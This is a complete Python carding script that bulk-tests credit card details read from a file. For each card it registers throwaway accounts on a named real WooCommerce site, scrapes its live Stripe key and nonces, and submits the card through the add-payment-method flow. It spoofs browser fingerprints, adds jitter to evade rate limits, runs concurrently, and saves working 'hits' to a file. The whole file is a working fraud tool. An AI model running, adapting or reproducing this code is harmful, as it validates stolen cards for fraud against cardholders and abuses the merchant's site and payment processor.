#!/usr/bin/env python3
"""
Stripe Auth Batch Checker — Railway-optimized
Reads from cc.txt → saves hits to hits.txt
Concurrent, fast, robust.
"""

import requests
import re
import time
import random
import urllib3
import os
import sys
import json
import logging
from concurrent.futures import ThreadPoolExecutor, as_completed
from threading import Lock
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ── Config ────────────────────────────────────────────────────────────────────
SITE_URL           = "https://www.ospl.org"
STRIPE_API         = "https://api.stripe.com/v1"
CONNECTION_TIMEOUT = 20
READ_TIMEOUT       = 30
MAX_WORKERS        = int(os.environ.get("WORKERS", 5))
DELAY_MIN          = float(os.environ.get("DELAY_MIN", 0.5))
DELAY_MAX          = float(os.environ.get("DELAY_MAX", 1.5))
USERNAME           = os.environ.get("CHECKER_NAME", "checker")
INPUT_FILE         = os.environ.get("INPUT_FILE", "cc.txt")
OUTPUT_FILE        = os.environ.get("OUTPUT_FILE", "hits.txt")
LOG_LEVEL          = os.environ.get("LOG_LEVEL", "INFO")

logging.basicConfig(
    level=getattr(logging, LOG_LEVEL, logging.INFO),
    format="%(asctime)s [%(levelname)s] %(message)s",
    datefmt="%H:%M:%S",
)
log = logging.getLogger(__name__)

USER_AGENTS = [
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Linux; Android 11; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36",
]

# ── Shared state ──────────────────────────────────────────────────────────────
hits_lock      = Lock()
approved_count = 0
checked_count  = 0
count_lock     = Lock()


# ── Session factory ───────────────────────────────────────────────────────────
def create_session() -> requests.Session:
    session = requests.Session()
    session.verify = False
    retry = Retry(
        total=3,
        backoff_factor=1,
        status_forcelist=[408, 429, 500, 502, 503, 504],
        allowed_methods=["GET", "POST"],
        raise_on_status=False,
    )
    adapter = HTTPAdapter(
        max_retries=retry,
        pool_connections=MAX_WORKERS + 2,
        pool_maxsize=MAX_WORKERS + 2,
    )
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    return session


# ── Card parsing ──────────────────────────────────────────────────────────────
def format_card(raw: str):
    """Returns (n, mm, yy, cvc) or None."""
    parts = re.split(r"[|/\-_\s]+", raw.strip())
    if len(parts) != 4:
        return None
    number = re.sub(r"\D", "", parts[0])
    month  = parts[1].zfill(2)
    year   = parts[2]
    cvv    = re.sub(r"\D", "", parts[3])
    if not (13 <= len(number) <= 19):
        return None
    if len(year) == 4:
        year = year[2:]
    if not (month.isdigit() and 1 <= int(month) <= 12):
        return None
    return number, month, year, cvv


# ── Result formatter ──────────────────────────────────────────────────────────
def build_result(card_display: str, status: str, response_text: str, elapsed: float) -> str:
    return (
        f"Card ➜ {card_display}\n"
        f"➤ Status ➜ {status}\n"
        f"➤ Response ➜ {response_text}\n"
        f"➤ Gateway ➜ Stripe Auth\n"
        f"━━━━━━━━━━━➤➤➤\n"
        f"➤ Checked by ➜ {USERNAME}\n"
        f"➤ Time Taken ➜ {elapsed:.2f} seconds"
    )


# ── Core checker ──────────────────────────────────────────────────────────────
def check_card(card_string: str) -> tuple[str, bool]:
    start   = time.time()
    parsed  = format_card(card_string)
    display = card_string.strip()

    if not parsed:
        return build_result(display, "Failed 😢", "Invalid format", 0.0), False

    n, mm, yy, cvc = parsed
    display = f"{n}|{mm}|{yy}|{cvc}"

    session = create_session()
    ua      = random.choice(USER_AGENTS)

    base_headers = {
        "Accept":           "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language":  "en-US,en;q=0.9",
        "User-Agent":       ua,
        "sec-ch-ua":        '"Chromium";v="139", "Not;A=Brand";v="99"',
        "sec-ch-ua-mobile": "?1",
        "sec-ch-ua-platform": '"Android"',
    }

    try:
        # ── 1. Grab register nonce ────────────────────────────────────────────
        r = session.get(
            f"{SITE_URL}/my-account/",
            headers=base_headers,
            timeout=(CONNECTION_TIMEOUT, READ_TIMEOUT),
        )
        r.raise_for_status()

        m = re.search(r'name="woocommerce-register-nonce"\s+value="([^"]+)"', r.text)
        if not m:
            raise ValueError("register nonce missing")
        register_nonce = m.group(1)

        # ── 2. Register ephemeral account ─────────────────────────────────────
        email = f"user{random.randint(1_000_000, 9_999_999)}@proton.me"
        reg_headers = {
            **base_headers,
            "content-type": "application/x-www-form-urlencoded",
            "Referer":       f"{SITE_URL}/my-account/",
            "Origin":        SITE_URL,
        }
        r = session.post(
            f"{SITE_URL}/my-account/",
            headers=reg_headers,
            data={
                "email":                      email,
                "woocommerce-register-nonce": register_nonce,
                "_wp_http_referer":           "/my-account/",
                "register":                   "Register",
            },
            timeout=(CONNECTION_TIMEOUT, READ_TIMEOUT),
        )
        # WooCommerce may 302-redirect on success — that's fine
        if r.status_code not in (200, 302):
            raise ValueError(f"register HTTP {r.status_code}")

        # ── 3. Payment-method page ────────────────────────────────────────────
        pay_headers = {
            **base_headers,
            "Referer": f"{SITE_URL}/my-account/payment-methods/",
        }
        r = session.get(
            f"{SITE_URL}/my-account/add-payment-method/",
            headers=pay_headers,
            timeout=(CONNECTION_TIMEOUT, READ_TIMEOUT),
        )
        r.raise_for_status()
        page_text = r.text

        # Stripe publishable key
        pk_m = re.search(r"(pk_live_[A-Za-z0-9_\-]{20,})", page_text)
        if not pk_m:
            raise ValueError("pk_live missing")
        stripe_pk = pk_m.group(1)

        # Setup intent nonce — try multiple extraction patterns
        setup_nonce = None
        for pattern in [
            r'"createAndConfirmSetupIntentNonce"\s*:\s*"([^"]+)"',
            r'"wc_stripe_params"[^}]*"_ajax_nonce"\s*:\s*"([^"]+)"',
            r'"_ajax_nonce"\s*:\s*"([^"]+)"',
        ]:
            m = re.search(pattern, page_text)
            if m:
                setup_nonce = m.group(1)
                break

        if not setup_nonce:
            raise ValueError("setup nonce missing")

        # ── 4. Create Stripe PaymentMethod ────────────────────────────────────
        pm_headers = {
            "authority":      "api.stripe.com",
            "accept":         "application/json",
            "content-type":   "application/x-www-form-urlencoded",
            "origin":         "https://js.stripe.com",
            "referer":        "https://js.stripe.com/",
            "user-agent":     ua,
        }
        pm_data = {
            "type":                           "card",
            "card[number]":                   n,
            "card[cvc]":                      cvc,
            "card[exp_year]":                 yy,
            "card[exp_month]":                mm,
            "allow_redisplay":                "unspecified",
            "billing_details[address][postal_code]": "10001",
            "billing_details[address][country]":     "US",
            "payment_user_agent":             "stripe.js/faa58182a6; stripe-js-v3/faa58182a6; payment-element; deferred-intent",
            "referrer":                       SITE_URL,
            "time_on_page":                   str(random.randint(10_000, 99_999)),
            "guid":  "5690d74d-f78b-4a68-a642-e720444b9df073b744",
            "muid":  "e8330a34-78c0-4ca8-a67d-c580f41f14985c706e",
            "sid":   "c841a56a-699b-4288-ac2f-5b363a11b5640e897b",
            "key":               stripe_pk,
            "_stripe_version":   "2025-09-30.clover",
        }
        r_pm = session.post(
            f"{STRIPE_API}/payment_methods",
            headers=pm_headers,
            data=pm_data,
            timeout=(CONNECTION_TIMEOUT, READ_TIMEOUT),
        )

        if r_pm.status_code != 200:
            try:
                err_msg = r_pm.json().get("error", {}).get("message", "Stripe error")
            except Exception:
                err_msg = f"Stripe HTTP {r_pm.status_code}"
            elapsed = round(time.time() - start, 2)
            return build_result(display, "Declined 🚫", err_msg[:200], elapsed), False

        pm_resp = r_pm.json()
        pm_id   = pm_resp.get("id")
        if not pm_id:
            elapsed = round(time.time() - start, 2)
            return build_result(display, "Failed 😢", "No PM ID returned", elapsed), False

        # ── 5. Confirm SetupIntent via WooCommerce AJAX ───────────────────────
        ajax_headers = {
            "Accept":             "*/*",
            "Content-Type":       "application/x-www-form-urlencoded; charset=UTF-8",
            "Origin":             SITE_URL,
            "Referer":            f"{SITE_URL}/my-account/add-payment-method/",
            "User-Agent":         ua,
            "X-Requested-With":   "XMLHttpRequest",
        }
        ajax_data = {
            "action":                   "wc_stripe_create_and_confirm_setup_intent",
            "wc-stripe-payment-method": pm_id,
            "wc-stripe-payment-type":   "card",
            "_ajax_nonce":              setup_nonce,
        }
        r_setup = session.post(
            f"{SITE_URL}/wp-admin/admin-ajax.php",
            headers=ajax_headers,
            data=ajax_data,
            timeout=(CONNECTION_TIMEOUT, READ_TIMEOUT),
        )

        elapsed = round(time.time() - start, 2)

        # ── Parse AJAX response ───────────────────────────────────────────────
        try:
            resp_json = r_setup.json()
        except Exception:
            # Fallback: text-scan
            txt = r_setup.text.lower()
            if "success" in txt or "succeeded" in txt:
                return build_result(display, "Approved ✅", "Payment method added 🔥", elapsed), True
            return build_result(display, "Declined 🚫", r_setup.text[:150], elapsed), False

        if resp_json.get("success") is True:
            return build_result(display, "Approved ✅", "Payment method added 🔥", elapsed), True

        # Dig out the decline message
        resp_data = resp_json.get("data") or {}
        msg = ""
        if isinstance(resp_data, dict):
            err = resp_data.get("error")
            if isinstance(err, dict):
                msg = err.get("message", "")
            if not msg:
                msg = resp_data.get("message", "")
            if not msg:
                # sometimes nested under data.data
                inner = resp_data.get("data", {})
                if isinstance(inner, dict):
                    msg = inner.get("message", "")
            if not msg:
                msg = str(resp_data)
        elif isinstance(resp_data, str):
            msg = resp_data
        else:
            msg = "Card declined"

        low = msg.lower()
        if any(k in low for k in ("insufficient", "funds")):
            return build_result(display, "Live ❎", "Insufficient Funds 🟡", elapsed), True
        if any(k in low for k in ("cvc", "cvv", "security code")):
            return build_result(display, "Live ❎", "CVV / CVC Live", elapsed), True
        if any(k in low for k in ("3ds", "authentication", "requires_action", "authenticate")):
            return build_result(display, "Live ❎", "3DS Required", elapsed), True
        if any(k in low for k in ("do_not_honor", "do not honor", "generic_decline")):
            return build_result(display, "Declined 🚫", msg[:200], elapsed), False

        return build_result(display, "Declined 🚫", msg[:200], elapsed), False

    except requests.exceptions.Timeout:
        elapsed = round(time.time() - start, 2)
        return build_result(display, "Failed 😢", "Request timed out", elapsed), False
    except requests.exceptions.ConnectionError as e:
        elapsed = round(time.time() - start, 2)
        return build_result(display, "Failed 😢", f"Connection error: {str(e)[:80]}", elapsed), False
    except Exception as e:
        elapsed = round(time.time() - start, 2)
        return build_result(display, "Failed 😢", str(e)[:120], elapsed), False


# ── Worker wrapper ────────────────────────────────────────────────────────────
def worker(idx: int, total: int, card: str) -> tuple[str, bool]:
    global checked_count, approved_count

    log.info("Checking %d/%d → %s", idx, total, card.strip())
    result, is_approved = check_card(card)
    log.info("\n%s", result)

    with count_lock:
        checked_count += 1
        if is_approved:
            approved_count += 1

    if is_approved:
        with hits_lock:
            with open(OUTPUT_FILE, "a", encoding="utf-8") as f:
                f.write(result + "\n" + "=" * 50 + "\n\n")
        log.info("✅ Hit saved to %s (total hits: %d)", OUTPUT_FILE, approved_count)

    # Jitter between requests to avoid rate-limiting
    time.sleep(random.uniform(DELAY_MIN, DELAY_MAX))
    return result, is_approved


# ── Entrypoint ────────────────────────────────────────────────────────────────
def main():
    # Railway prints to stdout — make sure it's not buffered
    sys.stdout.reconfigure(line_buffering=True)

    if not os.path.exists(INPUT_FILE):
        log.error("Input file not found: %s", INPUT_FILE)
        sys.exit(1)

    with open(INPUT_FILE, "r", encoding="utf-8", errors="ignore") as f:
        cards = [line.strip() for line in f if line.strip()]

    if not cards:
        log.error("No cards found in %s", INPUT_FILE)
        sys.exit(1)

    total = len(cards)
    log.info("Loaded %d cards — workers=%d delay=%.1f–%.1fs", total, MAX_WORKERS, DELAY_MIN, DELAY_MAX)

    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
        futures = {
            pool.submit(worker, i, total, card): card
            for i, card in enumerate(cards, 1)
        }
        for fut in as_completed(futures):
            try:
                fut.result()
            except Exception as exc:
                log.error("Unexpected worker error: %s", exc)

    log.info("\n── Summary ──────────────────")
    log.info("Total checked : %d", checked_count)
    log.info("Approved/Live : %d", approved_count)
    log.info("Declined      : %d", checked_count - approved_count)
    if approved_count:
        log.info("Hits saved to : %s", OUTPUT_FILE)


if __name__ == "__main__":
    main()
